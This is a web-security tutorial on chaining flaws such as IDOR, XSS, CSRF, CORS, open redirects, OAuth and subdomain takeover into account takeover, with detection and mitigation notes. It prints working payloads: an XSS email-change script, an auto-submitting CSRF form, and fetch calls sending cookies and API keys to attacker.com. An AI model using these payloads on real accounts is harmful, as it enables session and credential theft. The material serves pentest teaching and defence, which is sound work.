# Account Takeover Attack Chains

> **OWASP Mapping:** WSTG-BUSL-01 — Test Business Logic Data Validation
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-840 — Business Logic Errors
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

Account takeover (ATO) through vulnerability chaining represents one of the most impactful attack categories in web application security. Individual vulnerabilities that are rated as low or medium severity in isolation can be combined into chains that achieve full account compromise. An open redirect rated as informational, combined with an OAuth misconfiguration rated as low, produces an account takeover rated as critical.

Understanding ATO chains is essential for pentesters because bug bounty programs and security assessments often focus on demonstrating real-world impact. A report that says "open redirect on login page" gets a low payout. A report that demonstrates "open redirect on login page chains with OAuth state parameter reuse to achieve full account takeover of any user" commands the highest severity rating.

The methodology for finding ATO chains differs from single-vulnerability testing. Instead of trying to find one critical bug, the pentester catalogues every low and medium severity finding, then systematically explores how they can be connected. The mental model shifts from "is this vulnerability exploitable?" to "what can this vulnerability enable when combined with others?"

---

## Technical Deep-Dive

### Common ATO Chains

#### Chain 1: IDOR + Password Reset = ATO

**Components:**
- IDOR in password reset: reset token sent to attacker-observable location
- Predictable or leaking reset token

**Execution:**
```http
# Step 1: Initiate password reset for victim
POST /api/forgot-password HTTP/1.1
{"email": "victim@target.com"}

# Step 2: IDOR - access victim's reset token via user ID enumeration
GET /api/users/5678/notifications HTTP/1.1
Authorization: Bearer attacker_token

# Response includes the reset token
{
  "notifications": [
    {
      "type": "password_reset",
      "message": "Click here to reset: /reset?token=abc123def456"
    }
  ]
}

# Step 3: Use the token to reset victim's password
POST /api/reset-password HTTP/1.1
{"token": "abc123def456", "new_password": "AttackerP@ss!"}
```

**Variant:** IDOR in password reset lets you change the target email:
```http
POST /api/forgot-password HTTP/1.1
{"email": "victim@target.com", "user_id": 5678}

# Change user_id to victim's ID while keeping attacker's email
POST /api/forgot-password HTTP/1.1
{"email": "attacker@evil.com", "user_id": 5678}
# Reset link for victim's account sent to attacker's email
```

#### Chain 2: XSS + CSRF = ATO

**Components:**
- Stored or reflected XSS on any page within the application's origin
- CSRF-vulnerable sensitive action (email change, password change)

**Execution:**
```javascript
// XSS payload that changes the victim's email via CSRF
// Injected via stored XSS in a profile field, comment, or message

var xhr = new XMLHttpRequest();
xhr.open('POST', '/api/account/email', true);
xhr.setRequestHeader('Content-Type', 'application/json');

// Same-origin XSS means cookies are sent automatically
// Anti-CSRF token can be extracted from the page
var csrfToken = document.querySelector('meta[name="csrf-token"]').content;
xhr.setRequestHeader('X-CSRF-Token', csrfToken);

xhr.send(JSON.stringify({
    "new_email": "attacker@evil.com"
}));

// After email change, trigger password reset to attacker's email
setTimeout(function() {
    var xhr2 = new XMLHttpRequest();
    xhr2.open('POST', '/api/forgot-password', true);
    xhr2.setRequestHeader('Content-Type', 'application/json');
    xhr2.send(JSON.stringify({"email": "attacker@evil.com"}));
}, 2000);
```

**Why this chain works:** XSS executes in the victim's browser context with their session. CSRF protection (tokens, SameSite cookies) is bypassed because the XSS runs same-origin. The attacker changes the victim's email to their own, then uses password reset.

#### Chain 3: Subdomain Takeover + Cookie Scope = ATO

**Components:**
- Dangling DNS record pointing to unclaimed resource (Azure, AWS, GitHub Pages, etc.)
- Session cookies scoped to the parent domain (`.target.com` instead of `app.target.com`)

**Execution:**
```
1. Discover abandoned subdomain: old-blog.target.com CNAME points to unclaimed.azurewebsites.net
2. Claim the Azure resource, deploy attacker-controlled content
3. Session cookie is scoped: Set-Cookie: session=abc123; Domain=.target.com
4. Attacker's page on old-blog.target.com can read the session cookie
5. JavaScript on the controlled subdomain exfiltrates the cookie:

<script>
    // Cookie is accessible because it's scoped to .target.com
    fetch('https://attacker.com/steal?cookie=' + document.cookie);
</script>

6. Attacker uses stolen session cookie to access victim's account on app.target.com
```

**Discovery automation:**
```bash
# Find subdomains with dangling CNAME records
subfinder -d target.com | while read sub; do
    cname=$(dig +short CNAME $sub)
    if [ ! -z "$cname" ]; then
        if ! host $cname > /dev/null 2>&1; then
            echo "DANGLING: $sub -> $cname"
        fi
    fi
done
```

#### Chain 4: Open Redirect + OAuth = ATO

**Components:**
- Open redirect on the target application
- OAuth flow that does not strictly validate redirect_uri

**Execution:**
```
1. Legitimate OAuth flow:
   https://auth.provider.com/authorize?
     client_id=TARGET_APP&
     redirect_uri=https://target.com/callback&
     response_type=code&
     state=random

2. Manipulated flow with open redirect:
   https://auth.provider.com/authorize?
     client_id=TARGET_APP&
     redirect_uri=https://target.com/redirect?url=https://attacker.com/steal&
     response_type=code&
     state=random

3. OAuth provider redirects to:
   https://target.com/redirect?url=https://attacker.com/steal&code=AUTH_CODE

4. Target's open redirect sends victim to:
   https://attacker.com/steal?code=AUTH_CODE

5. Attacker exchanges the authorization code for an access token
```

**Variations:**
- `redirect_uri` allows path traversal: `https://target.com/callback/../redirect?url=...`
- `redirect_uri` allows subdomain wildcards: `https://evil.target.com/callback`
- OAuth uses implicit flow (token in fragment) -- requires different exfiltration

#### Chain 5: Email Change Without Re-auth + CSRF = ATO

**Components:**
- Email change does not require current password re-entry
- No CSRF protection on email change endpoint (or bypassable CSRF)

**Execution:**
```html
<!-- Hosted on attacker's site, victim visits while logged in -->
<html>
<body onload="document.forms[0].submit()">
<form action="https://target.com/api/account/change-email" method="POST">
    <input type="hidden" name="new_email" value="attacker@evil.com">
</form>
</body>
</html>
```

After the email is changed:
1. Attacker requests password reset
2. Reset link goes to attacker@evil.com
3. Attacker resets password and has full account access

#### Chain 6: CORS Misconfiguration + Session Token = ATO

**Components:**
- CORS policy reflects the Origin header: `Access-Control-Allow-Origin: https://evil.com`
- `Access-Control-Allow-Credentials: true` is set
- Sensitive data (session token, API key, PII) in API responses

**Execution:**
```javascript
// Hosted on attacker.com, victim visits while authenticated to target.com
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://target.com/api/account/details', true);
xhr.withCredentials = true;  // Send cookies cross-origin
xhr.onreadystatechange = function() {
    if (xhr.readyState === 4) {
        // Extract session token or API key from response
        var data = JSON.parse(xhr.responseText);
        fetch('https://attacker.com/exfil', {
            method: 'POST',
            body: JSON.stringify({
                api_key: data.api_key,
                session: data.session_token
            })
        });
    }
};
xhr.send();
```

### Methodology for Identifying Chainable Vulnerabilities

**Step 1: Catalogue all findings**

Create a matrix of every vulnerability found, regardless of severity:

| ID | Vulnerability | Severity | What it provides |
|---|---|---|---|
| V1 | Reflected XSS on search | Medium | JavaScript execution in victim's browser |
| V2 | No CSRF on email change | Low | Ability to change email if victim visits attacker page |
| V3 | Open redirect on /login | Info | Redirect users to arbitrary URL |
| V4 | IDOR on /api/users/{id} | Medium | Read other users' profile data |
| V5 | CORS reflects origin | Low | Cross-origin data access |
| V6 | Session cookie lacks SameSite | Info | Cookies sent on cross-origin requests |

**Step 2: Map capabilities to ATO requirements**

For account takeover, you need one of:
- Victim's session token (steal it)
- Victim's credentials (steal or reset them)
- Victim's email (change it, then reset password)
- OAuth token (intercept it)

Map each vulnerability to what it contributes toward these goals.

**Step 3: Build chains**

```
V1 (XSS) --> execute JS in victim context --> V2 (no CSRF on email change) --> change email --> password reset --> ATO

V3 (open redirect) --> if OAuth is used --> intercept auth code --> ATO

V5 (CORS) + V6 (no SameSite) --> read API response cross-origin --> if response contains session token --> ATO

V4 (IDOR) --> read victim's data --> if data includes reset token or security answers --> ATO
```

**Step 4: Validate the chain end-to-end**

Build a proof-of-concept that demonstrates the full chain from initial interaction to account compromise. Test it against a test account you control.

### Documenting Chains for Maximum Report Impact

Structure chain reports to demonstrate escalation clearly:

```
Title: Account Takeover via XSS + CSRF Email Change Chain

Severity: Critical (P1)

Individual Vulnerabilities:
1. Stored XSS in user profile bio (Medium)
2. Email change endpoint lacks CSRF protection (Low)
3. Email change does not require password re-entry (Low)
4. Password reset sends link to current email (Expected behavior)

Attack Chain:
Step 1: Attacker injects XSS payload in their profile bio
Step 2: Victim views attacker's profile
Step 3: XSS executes, silently changes victim's email to attacker's
Step 4: Attacker initiates password reset
Step 5: Reset link arrives at attacker's email
Step 6: Attacker resets password, gaining full account access

Impact: Any user who views the attacker's profile has their account
fully compromised. At scale, this enables mass account takeover.

Proof of Concept: [full reproduction steps with screenshots]
```

### Real-World ATO Chain Examples from Bug Bounties

**Example 1: Shopify ATO via SSRF + Internal API**
A researcher discovered an SSRF that could reach internal APIs. The internal API allowed reading user tokens without authentication. Chain: SSRF to internal network --> read internal API --> extract admin session tokens --> full admin ATO.

**Example 2: Facebook ATO via GraphQL + Race Condition**
A race condition in GraphQL allowed binding an attacker's phone number to a victim's account by sending concurrent requests. The phone number then served as a password recovery method.

**Example 3: Uber ATO via Subdomain Takeover**
An unclaimed subdomain (previously used for a marketing campaign) had a CNAME pointing to an expired Heroku app. Session cookies scoped to `.uber.com` were accessible from the taken-over subdomain.

### Additional Chain Patterns

**Host header injection + password reset:**
```http
POST /forgot-password HTTP/1.1
Host: attacker.com

{"email": "victim@target.com"}
```
If the application uses the Host header to construct the reset URL, the link points to attacker.com, leaking the reset token.

**Cache poisoning + XSS:**
Poison a CDN cache to serve XSS to all visitors of a page. The XSS then steals sessions at scale.

**SQL injection + password hash extraction:**
Even blind SQL injection can extract password hashes character by character. Combined with weak hashing (MD5, SHA1 without salt), this yields credentials.

---

## Detection & Mitigation Awareness

**Detection indicators for ATO chains:**
- Email changed and password reset in quick succession
- Profile modifications originating from different IPs or geolocations than usual
- Multiple account actions (email change, password change, MFA change) in a single session
- Login from a new device immediately after a password reset

**Defenses that break common chains:**
- Re-authentication required for sensitive account changes (email, password, MFA)
- SameSite=Strict cookies preventing cross-origin request attachment
- Notification to original email when email address is changed
- Step-up authentication for high-risk actions
- Strict CORS policies (no origin reflection, no credentials with wildcards)
- Content Security Policy preventing inline script execution

---

## Cross-References

- [Password Reset Flaws](../04-authentication-attacks/password-reset-flaws.md) -- password reset as chain component
- [CORS Misconfiguration](../07-client-side-attacks/cors-misconfiguration.md) -- CORS as chain component
- [IDOR](../05-authorization-attacks/idor.md) -- IDOR as chain component
- [CSRF](../07-client-side-attacks/csrf.md) -- CSRF as chain component
- [XSS](../07-client-side-attacks/xss.md) -- XSS as chain component
- [OAuth Attacks](../04-authentication-attacks/oauth-attacks.md) -- OAuth as chain component

---

## References

- OWASP Testing Guide: Business Logic Testing
- CWE-840: Business Logic Errors
- HackerOne Hacktivity: Account Takeover reports (public disclosures)
- "Real-World Bug Hunting" by Peter Yaworski
- "Bug Bounty Bootcamp" by Vickie Li -- Chaining Vulnerabilities chapter
- PortSwigger Research: "Advanced OAuth Attack Techniques"
